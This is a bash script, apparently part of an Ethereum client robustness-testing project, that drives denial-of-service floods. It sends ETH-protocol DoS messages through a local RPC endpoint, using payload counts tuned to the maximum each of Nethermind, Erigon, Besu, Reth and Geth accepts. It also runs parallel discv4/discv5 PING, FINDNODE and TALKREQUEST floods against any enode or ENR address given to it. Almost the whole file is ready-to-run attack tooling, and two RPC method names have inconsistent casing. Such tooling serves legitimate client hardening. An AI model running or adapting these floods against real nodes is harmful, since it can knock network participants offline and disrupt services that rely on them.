#!/bin/bash

# Usage: ./eth_dos.sh [msg type] [clientname] [port]
# Example: ./eth_dos.sh newPooledTransactionHashesDoS nethermind 10501
#
# For DoS funcs that pre-generate a payload, the count is looked up from
# CLIENT_COUNTS below, so each client can be tested with the maximum
# packet size that the client accepts.

COMMAND="$1"
CLIENT="${2:-nethermind}"
PORT="${3:-10545}"
RPC_URL="http://localhost:$PORT"
PEER_ID=""


SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
DEVP2P_BIN="${DEVP2P_BIN:-go run ${SCRIPT_DIR}/cmd/devp2p}"
DOS_PARALLEL="${DOS_PARALLEL:-1}"

# Per-client pre-generate counts.
declare -A CLIENT_COUNTS=(
    # nethermind
    [nethermind-newPooledTransactionHashesDoS]=16384
    [nethermind-newBlockHashesDoS]=16384
    [nethermind-transactionsDoS]=4096
    [nethermind-pooledTransactionsDoS]=16384
    [nethermind-blockHeadersDoS]=512
    [nethermind-requestBlockHeaderDoS]=1024
    [nethermind-requestBodiesDoS]=256
    [nethermind-blockBodiesDoS]=256
    [nethermind-requestPooledTransactionsDoS]=16384
    [nethermind-requestReceiptsDoS]=16384
    [nethermind-receiptsDoS]=16384

    # erigon
    [erigon-newBlockHashesDoS]=275940
    [erigon-transactionsDoS]=96220
    [erigon-requestBlockHeaderDoS]=1024
    [erigon-blockHeadersDoS]=20681
    [erigon-requestBodiesDoS]=1024
    [erigon-blockBodiesDoS]=1
    [erigon-newPooledTransactionHashesDoS]=284807
    [erigon-requestPooledTransactionsDoS]=256
    [erigon-pooledTransactionsDoS]=96219
    [erigon-requestReceiptsDoS]=1024
    [erigon-receiptsDoS]=1310717

    # besu
    [besu-newBlockHashesDoS]=441505
    [besu-transactionsDoS]=153952
    [besu-requestBlockHeaderDoS]=512
    [besu-blockHeadersDoS]=33091
    [besu-requestBodiesDoS]=128
    [besu-blockBodiesDoS]=147198
    [besu-newPooledTransactionHashesDoS]=455690
    [besu-requestPooledTransactionsDoS]=256
    [besu-pooledTransactionsDoS]=153952
    [besu-requestReceiptsDoS]=256
    [besu-receiptsDoS]=2097150

    # reth
    [reth-newBlockHashesDoS]=275940
    [reth-transactionsDoS]=96219
    [reth-requestBlockHeaderDoS]=1024
    [reth-blockHeadersDoS]=20681
    [reth-requestBodiesDoS]=1024
    [reth-blockBodiesDoS]=91998
    [reth-newPooledTransactionHashesDoS]=284807
    [reth-requestPooledTransactionsDoS]=256
    [reth-pooledTransactionsDoS]=96219
    [reth-requestReceiptsDoS]=1024
    [reth-receiptsDoS]=1310718

    # geth
    [geth-newBlockHashesDoS]=275940
    [geth-transactionsDoS]=5000
    [geth-requestBlockHeaderDoS]=2048
    [geth-blockHeadersDoS]=20681
    [geth-requestBodiesDoS]=2048
    [geth-blockBodiesDoS]=91998
    [geth-newPooledTransactionHashesDoS]=284807
    [geth-requestPooledTransactionsDoS]=317750
    [geth-pooledTransactionsDoS]=96219
    [geth-requestReceiptsDoS]=2048
    [geth-receiptsDoS]=1310718
)

# Function to make RPC calls
make_rpc_call() {
    local method=$1
    local params=$2

    curl -X POST -H "Content-Type: application/json" --data "{
    \"jsonrpc\":\"2.0\",
    \"method\":\"eth_${method}\",
    \"params\":[${params}],
    \"id\":1
    }" $RPC_URL
}

# Look up the pre-generate count for the given client+command and exit on miss.
get_count() {
    local key="${CLIENT}-${COMMAND}"
    local val="${CLIENT_COUNTS[$key]}"
    if [ -z "$val" ]; then
        echo "Error: no count configured for $key" >&2
        echo "Add an entry to CLIENT_COUNTS in $0" >&2
        exit 1
    fi
    echo "$val"
}

# Function to show usage
show_usage() {
    echo "Usage: $0 <msg type> <clientname> <port>"
    echo "Example: $0 newPooledTransactionHashesDoS nethermind 10501"
    echo ""
    echo "Available commands:"
    echo "  # ETH Protocol DoS Commands (count parameterised):"
    echo "  blockHeadersDoS"
    echo "  blockBodiesDoS"
    echo "  receiptsDoS"
    echo "  newBlockHashesDoS"
    echo "  pooledTransactionsDoS"
    echo "  newPooledTransactionHashesDoS"
    echo "  transactionsDoS"
    echo "  requestBlockHeaderDoS"
    echo "  requestReceiptsDoS"
    echo "  requestBodiesDoS"
    echo "  requestPooledTransactionsDoS"
    echo ""
    echo "  # ETH Protocol DoS Commands (no count):"
    echo "  newBlockDoS"
    echo "  statusDoS"
    echo "  handshakeDoS"
    echo "  pingDoS"
    echo "  blockRangeUpdateDoS"
    echo ""

    echo "  # Discovery DoS Commands (run via devp2p binary; no geth required)"
    echo "  # Usage: $0 <discCommand> <enode-or-enr>"
    echo "  # Env:   DEVP2P_BIN=/path/to/devp2p (default: 'go run ./cmd/devp2p')"
    echo "  #        DOS_PARALLEL=N            (concurrent senders for *dos, default 1)"
    echo "    DoS attacks (continuous, run until Ctrl+C):"
    echo "      pingv5           - Flood v5 PING messages"
    echo "      findnodev5       - Flood v5 FINDNODE requests"
    echo "      talkv5           - Flood v5 TALKREQUEST messages"
    echo "      pingv4           - Flood v4 PING messages"
    echo "      findnodev4       - Flood v4 FINDNODE requests"
    echo "      enrrequestv4     - Flood v4 ENRREQUEST messages"
    echo "    Single request tests:"
    echo "      pingv5-single        - Send single v5 ping and wait for pong"
    echo "      findnodev5-single    - Send single v5 findnode and print neighbors"
    echo "      talkv5-single        - Send single v5 talk request and print response"
    echo "      pingv4-single        - Send single v4 ping and wait for pong"
    echo "      findnodev4-single    - Send single v4 findnode and print neighbors"
    echo "      enrrequestv4-single  - Send single v4 ENRRequest and print record"
    echo ""
    echo "  # Examples"
    echo "  #   $0 pingv5-single        enr:-Iu4QM...   # one-shot v5 ping"
    echo "  #   $0 pingv5               enr:-Iu4QM...   # continuous v5 ping flood"
    echo "  #   DOS_PARALLEL=16 $0 findnodev4 enode://abc...@1.2.3.4:30303"
    echo ""

    echo "  # Control Commands:"
    echo "  stopDoS"
    echo "  help"
}

# Main script
if [ -z "$COMMAND" ]; then
    show_usage
    exit 1
fi
case "$COMMAND" in
    # ETH Protocol DoS Commands that take a pre-generate count
    "newPooledTransactionHashesDoS")
        COUNT=$(get_count) || exit 1
        make_rpc_call "newPooledTransactionHashesDoS" "\"$PEER_ID\", $COUNT"
        ;;
    "newBlockHashesDoS")
        COUNT=$(get_count) || exit 1
        make_rpc_call "newBlockHashesDoS" "\"$PEER_ID\", $COUNT"
        ;;
    "transactionsDoS")
        COUNT=$(get_count) || exit 1
        make_rpc_call "transactionsDoS" "\"$PEER_ID\", $COUNT"
        ;;
    "pooledTransactionsDoS")
        COUNT=$(get_count) || exit 1
        make_rpc_call "pooledTransactionsDoS" "\"$PEER_ID\", $COUNT"
        ;;
    "blockHeadersDoS")
        COUNT=$(get_count) || exit 1
        make_rpc_call "blockHeadersDoS" "\"$PEER_ID\", $COUNT"
        ;;
    "requestBlockHeaderDoS")
        COUNT=$(get_count) || exit 1
        make_rpc_call "requestBlockHeaderDoS" "\"$PEER_ID\", $COUNT"
        ;;
    "requestBodiesDoS")
        COUNT=$(get_count) || exit 1
        make_rpc_call "requestBodiesDos" "\"$PEER_ID\", $COUNT"
        ;;
    "blockBodiesDoS")
        COUNT=$(get_count) || exit 1
        make_rpc_call "blockBodiesDoS" "\"$PEER_ID\", $COUNT"
        ;;
    "requestPooledTransactionsDoS")
        COUNT=$(get_count) || exit 1
        make_rpc_call "getPooledTransactionsDoS" "\"$PEER_ID\", $COUNT"
        ;;
    "requestReceiptsDoS")
        COUNT=$(get_count) || exit 1
        make_rpc_call "requestReceiptsDos" "\"$PEER_ID\", $COUNT"
        ;;
    "receiptsDoS")
        COUNT=$(get_count) || exit 1
        make_rpc_call "receiptsDoS" "\"$PEER_ID\", $COUNT"
        ;;

    # ETH Protocol DoS Commands without a pre-generate count
    "newBlockDoS")
        make_rpc_call "newBlockDoS" "\"$PEER_ID\""
        ;;
    "statusDoS")
        make_rpc_call "statusDoS" "\"$PEER_ID\""
        ;;
    "handshakeDoS")
        make_rpc_call "handshakeDoS" "\"$PEER_ID\""
        ;;
    "pingDoS")
        make_rpc_call "pingDoS" "\"$PEER_ID\""
        ;;
    "blockRangeUpdateDoS")
        make_rpc_call "blockRangeUpdateDoS" "\"$PEER_ID\""
        ;;

    # Control Commands
    "stopDoS")
        make_rpc_call "stopDoS" ""
        ;;

    # Discovery DoS commands. Shell out to the devp2p binary; second arg is
    # the target node (enr:... or enode://...). DoS variants run until the
    # user interrupts (Ctrl+C). Override DOS_PARALLEL or DEVP2P_BIN via env.
    "pingv5"|"findnodev5"|"talkv5"|"pingv4"|"findnodev4"|"enrrequestv4"|\
    "pingv5-single"|"findnodev5-single"|"talkv5-single"|\
    "pingv4-single"|"findnodev4-single"|"enrrequestv4-single")
        NODE="$2"
        if [ -z "$NODE" ]; then
            echo "Usage: $0 $COMMAND <enode-or-enr>" >&2
            exit 1
        fi
        case "$COMMAND" in
            "pingv5")              SUB=(discv5 pingdos     --parallel "$DOS_PARALLEL") ;;
            "findnodev5")          SUB=(discv5 findnodedos --parallel "$DOS_PARALLEL") ;;
            "talkv5")              SUB=(discv5 talkdos     --parallel "$DOS_PARALLEL") ;;
            "pingv4")              SUB=(discv4 pingdos     --parallel "$DOS_PARALLEL") ;;
            "findnodev4")          SUB=(discv4 findnodedos --parallel "$DOS_PARALLEL") ;;
            "enrrequestv4")        SUB=(discv4 requestenrdos --parallel "$DOS_PARALLEL") ;;
            "pingv5-single")       SUB=(discv5 ping)       ;;
            "findnodev5-single")   SUB=(discv5 findnode)   ;;
            "talkv5-single")       SUB=(discv5 talk)       ;;
            "pingv4-single")       SUB=(discv4 ping)       ;;
            "findnodev4-single")   SUB=(discv4 findnode)   ;;
            "enrrequestv4-single") SUB=(discv4 requestenr) ;;
        esac
        # shellcheck disable=SC2086
        exec $DEVP2P_BIN "${SUB[@]}" "$NODE"
        ;;
    "help")
        show_usage
        ;;
    *)
        echo "Unknown command: $1"
        show_usage
        exit 1
        ;;
esac
